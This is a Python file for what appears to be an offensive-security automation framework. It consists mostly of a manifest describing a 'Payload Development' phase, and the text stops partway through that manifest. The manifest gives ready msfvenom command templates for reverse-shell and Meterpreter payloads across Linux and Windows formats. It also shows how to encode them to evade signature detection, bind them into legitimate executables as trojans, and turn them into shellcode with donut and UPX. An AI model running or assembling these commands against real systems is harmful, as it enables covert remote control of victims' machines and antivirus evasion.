#!/usr/bin/env python3
import hashlib
import json
import os
import re
import shutil
import subprocess
import sys
import time
import urllib.parse

VERSION = "1.0.0"
PHASE = {"id": "payload", "name": "Payload Development", "order": 4}
RUNNER = "script"
BINARY = "phases/payload/payload.py"

MANIFEST = json.loads(r'''
{
  "schema": 1,
  "phase": {
    "id": "payload",
    "name": "Payload Development",
    "order": 4
  },
  "capabilities": [
    {
      "id": "payload.shellcode-generation",
      "phase": "payload",
      "label": "SHELLCODE GENERATION",
      "summary": "Multi platform shellcode and executable payload generation",
      "risk": "R1",
      "noise": "silent",
      "mitre": [
        "T1588.001",
        "T1587.001"
      ],
      "platforms": [
        "linux",
        "android",
        "windows"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "artifact:payload"
      ],
      "inputs": [
        {
          "key": "lhost",
          "type": "target",
          "required": true
        },
        {
          "key": "lport",
          "type": "port",
          "required": true
        }
      ],
      "operations": [
        {
          "name": "Linux ELF",
          "label": "Linux ELF",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_shellcode_generation_linux_elf_msfvenom.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "-p",
            "linux/x64/shell_reverse_tcp",
            "LHOST={lhost}",
            "LPORT={lport}",
            "-f",
            "elf",
            "-o",
            "{artifacts}/rev.elf"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Windows EXE",
          "label": "Windows EXE",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_shellcode_generation_windows_exe_msfvenom.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "-p",
            "windows/x64/shell_reverse_tcp",
            "LHOST={lhost}",
            "LPORT={lport}",
            "-f",
            "exe",
            "-o",
            "{artifacts}/rev.exe"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Raw Shellcode",
          "label": "Raw Shellcode",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_shellcode_generation_raw_shellcode_msfvenom.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "-p",
            "windows/x64/shell_reverse_tcp",
            "LHOST={lhost}",
            "LPORT={lport}",
            "-f",
            "c"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Python Payload",
          "label": "Python Payload",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_shellcode_generation_python_payload_msfvenom.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "-p",
            "linux/x64/shell_reverse_tcp",
            "LHOST={lhost}",
            "LPORT={lport}",
            "-f",
            "python"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "PowerShell Payload",
          "label": "PowerShell Payload",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_shellcode_generation_powershell_payload_msfvenom.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "-p",
            "windows/x64/shell_reverse_tcp",
            "LHOST={lhost}",
            "LPORT={lport}",
            "-f",
            "psh"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "HTTPS Meterpreter",
          "label": "HTTPS Meterpreter",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_shellcode_generation_https_meterpreter_msfvenom.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "-p",
            "windows/x64/meterpreter/reverse_https",
            "LHOST={lhost}",
            "LPORT={lport}",
            "-f",
            "exe",
            "-o",
            "{artifacts}/rev_https.exe"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Linux So Stage",
          "label": "Linux So Stage",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_shellcode_generation_linux_so_stage_msfvenom.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "-p",
            "linux/x64/meterpreter/reverse_tcp",
            "LHOST={lhost}",
            "LPORT={lport}",
            "-f",
            "so",
            "-o",
            "{artifacts}/rev.so"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "DLL Payload",
          "label": "DLL Payload",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_shellcode_generation_dll_payload_msfvenom.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "-p",
            "windows/x64/meterpreter/reverse_tcp",
            "LHOST={lhost}",
            "LPORT={lport}",
            "-f",
            "dll",
            "-o",
            "{artifacts}/rev.dll"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Payload List",
          "label": "Payload List",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_shellcode_generation_payload_list_msfvenom.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "--list",
            "payloads"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Format List",
          "label": "Format List",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_shellcode_generation_format_list_msfvenom.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "--list",
            "formats"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Encoder List",
          "label": "Encoder List",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_shellcode_generation_encoder_list_msfvenom.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "--list",
            "encoders"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Mettle Handler Prep",
          "label": "Mettle Handler Prep",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_shellcode_generation_mettle_handler_prep_msfconsole.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "msfconsole",
          "args": [
            "-q",
            "-x",
            "search meterpreter_reverse_tcp",
            "-x",
            "exit"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    },
    {
      "id": "payload.payload-encoding",
      "phase": "payload",
      "label": "PAYLOAD ENCODING",
      "summary": "Encode and obfuscate payloads against signature detection",
      "risk": "R1",
      "noise": "silent",
      "mitre": [
        "T1588.001",
        "T1587.001"
      ],
      "platforms": [
        "linux",
        "android",
        "windows"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "artifact:payload"
      ],
      "inputs": [
        {
          "key": "lhost",
          "type": "target",
          "required": true
        },
        {
          "key": "lport",
          "type": "port",
          "required": true
        }
      ],
      "operations": [
        {
          "name": "Shikata Encode",
          "label": "Shikata Encode",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_encoding_shikata_encode_msfvenom.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "-p",
            "windows/meterpreter/reverse_tcp",
            "LHOST={lhost}",
            "LPORT={lport}",
            "-e",
            "x86/shikata_ga_nai",
            "-i",
            "5",
            "-f",
            "exe",
            "-o",
            "{artifacts}/encoded.exe"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "XOR Encode",
          "label": "XOR Encode",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_encoding_xor_encode_msfvenom.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "-p",
            "linux/x64/shell_reverse_tcp",
            "LHOST={lhost}",
            "LPORT={lport}",
            "-e",
            "x64/xor",
            "-f",
            "elf",
            "-o",
            "{artifacts}/encoded.elf"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Dynamic Encode",
          "label": "Dynamic Encode",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_encoding_dynamic_encode_msfvenom.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "-p",
            "windows/x64/meterpreter/reverse_tcp",
            "LHOST={lhost}",
            "LPORT={lport}",
            "-e",
            "x64/xor_dynamic",
            "-i",
            "3",
            "-f",
            "exe",
            "-o",
            "{artifacts}/encoded_dyn.exe"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Blokulous Encode",
          "label": "Blokulous Encode",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_encoding_blokulous_encode_msfvenom.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "-p",
            "windows/meterpreter/reverse_tcp",
            "LHOST={lhost}",
            "LPORT={lport}",
            "-e",
            "x86/bloxor",
            "-f",
            "exe"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Base64 Encode",
          "label": "Base64 Encode",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_encoding_base64_encode_base64.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "base64",
          "args": [
            "-w0",
            "{lhost}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Hex Encode",
          "label": "Hex Encode",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_encoding_hex_encode_xxd.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "xxd",
          "args": [
            "-p",
            "{lhost}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "AES Envelope",
          "label": "AES Envelope",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_encoding_aes_envelope_openssl.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "openssl",
          "args": [
            "enc",
            "-aes-256-cbc",
            "-salt",
            "-pbkdf2",
            "-in",
            "{artifacts}/rev.elf",
            "-out",
            "{artifacts}/rev.elf.enc",
            "-pass",
            "pass:tsec"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Compress Payload",
          "label": "Compress Payload",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_encoding_compress_payload_gzip.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "gzip",
          "args": [
            "-9",
            "-k",
            "{artifacts}/rev.elf"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "UPX Pack",
          "label": "UPX Pack",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_encoding_upx_pack_upx.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "upx",
          "args": [
            "--best",
            "{artifacts}/rev.elf"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Bad Chars Avoid",
          "label": "Bad Chars Avoid",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_encoding_bad_chars_avoid_msfvenom.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "-p",
            "windows/x64/shell_reverse_tcp",
            "LHOST={lhost}",
            "LPORT={lport}",
            "-b",
            "\\\\x00\\\\x0a\\\\x0d",
            "-f",
            "c"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Smallest Payload",
          "label": "Smallest Payload",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_encoding_smallest_payload_msfvenom.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "-p",
            "linux/x64/exec",
            "CMD=/bin/sh",
            "-f",
            "c"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Passphrase Generate",
          "label": "Passphrase Generate",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_encoding_passphrase_generate_pwgen.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "pwgen",
          "args": [
            "-s",
            "32",
            "1"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    },
    {
      "id": "payload.binary-weaponization",
      "phase": "payload",
      "label": "BINARY WEAPONIZATION",
      "summary": "Bind payloads into legitimate binaries and pack artifacts",
      "risk": "R1",
      "noise": "silent",
      "mitre": [
        "T1588.001",
        "T1587.001"
      ],
      "platforms": [
        "linux",
        "android",
        "windows"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "artifact:payload"
      ],
      "inputs": [
        {
          "key": "lhost",
          "type": "target",
          "required": true
        },
        {
          "key": "lport",
          "type": "port",
          "required": true
        },
        {
          "key": "template",
          "type": "file",
          "required": false
        }
      ],
      "operations": [
        {
          "name": "Bind To EXE",
          "label": "Bind To EXE",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_binary_weaponization_bind_to_exe_msfvenom.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "template",
              "type": "text",
              "required": false,
              "default": "",
              "help": "template"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "-p",
            "windows/x64/meterpreter/reverse_tcp",
            "LHOST={lhost}",
            "LPORT={lport}",
            "-x",
            "{template}",
            "-k",
            "-f",
            "exe",
            "-o",
            "{artifacts}/bound.exe"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Bind To Binary",
          "label": "Bind To Binary",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_binary_weaponization_bind_to_binary_msfvenom.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "template",
              "type": "text",
              "required": false,
              "default": "",
              "help": "template"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "-p",
            "windows/x64/shell_reverse_tcp",
            "LHOST={lhost}",
            "LPORT={lport}",
            "-x",
            "{template}",
            "-f",
            "exe",
            "-o",
            "{artifacts}/bound_plain.exe"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Binary Pack",
          "label": "Binary Pack",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_binary_weaponization_binary_pack_upx.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "template",
              "type": "text",
              "required": false,
              "default": "",
              "help": "template"
            }
          ],
          "runner": "script",
          "binary": "upx",
          "args": [
            "--best",
            "{template}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "PE To Shellcode",
          "label": "PE To Shellcode",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_binary_weaponization_pe_to_shellcode_donut.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "template",
              "type": "text",
              "required": false,
              "default": "",
              "help": "template"
            }
          ],
          "runner": "script",
          "binary": "donut",
          "args": [
            "-f",
            "1",
            "-a",
            "2",
            "-o",
            "{artifacts}/loader.bin",
            "{template}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Encrypted Shellcode",
          "label": "Encrypted Shellcode",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_binary_weaponization_encrypted_shellcode_donut.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "template",
              "type": "text",
              "required": false,
              "default": "",
              "help": "template"
            }
          ],
          "runner": "script",
          "binary": "donut",
          "args": [
            "-f",
            "1",
            "-z",
            "2",
            "-o",
            "{artifacts}/loader_enc.bin",
            "{template}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Artifact Verify",
          "label": "Artifact Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_binary_weaponization_artifact_verify_file.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "template",
              "type": "text",
              "required": false,
              "default": "",
              "help": "template"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{artifacts}/bound.exe"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Artifact Hash",
          "label": "Artifact Hash",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_binary_weaponization_artifact_hash_sha256sum.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "template",
              "type": "text",
              "required": false,
              "default": "",
              "help": "template"
            }
          ],
          "runner": "script",
          "binary": "sha256sum",
          "args": [
            "{artifacts}/bound.exe"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Artifact Strings",
          "label": "Artifact Strings",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_binary_weaponization_artifact_strings_strings.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "template",
              "type": "text",
              "required": false,
              "default": "",
              "help": "template"
            }
          ],
          "runner": "script",
          "binary": "strings",
          "args": [
            "-n",
            "8",
            "{artifacts}/bound.exe"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Artifact Headers",
          "label": "Artifact Headers",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_binary_weaponization_artifact_headers_objdump.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "template",
              "type": "text",
              "required": false,
              "default": "",
              "help": "template"
            }
          ],
          "runner": "script",
          "binary": "objdump",
          "args": [
            "-x",
            "{artifacts}/bound.exe"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "ELF Artifact Check",
          "label": "ELF Artifact Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_binary_weaponization_elf_artifact_check_readelf.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "template",
              "type": "text",
              "required": false,
              "default": "",
              "help": "template"
            }
          ],
          "runner": "script",
          "binary": "readelf",
          "args": [
            "-h",
            "{artifacts}/rev.elf"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Section Strip",
          "label": "Section Strip",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_binary_weaponization_section_strip_objcopy.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "template",
              "type": "text",
              "required": false,
              "default": "",
              "help": "template"
            }
          ],
          "runner": "script",
          "binary": "objcopy",
          "args": [
            "--strip-all",
            "{artifacts}/rev.elf",
            "rev_stripped.elf"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Artifact Inventory",
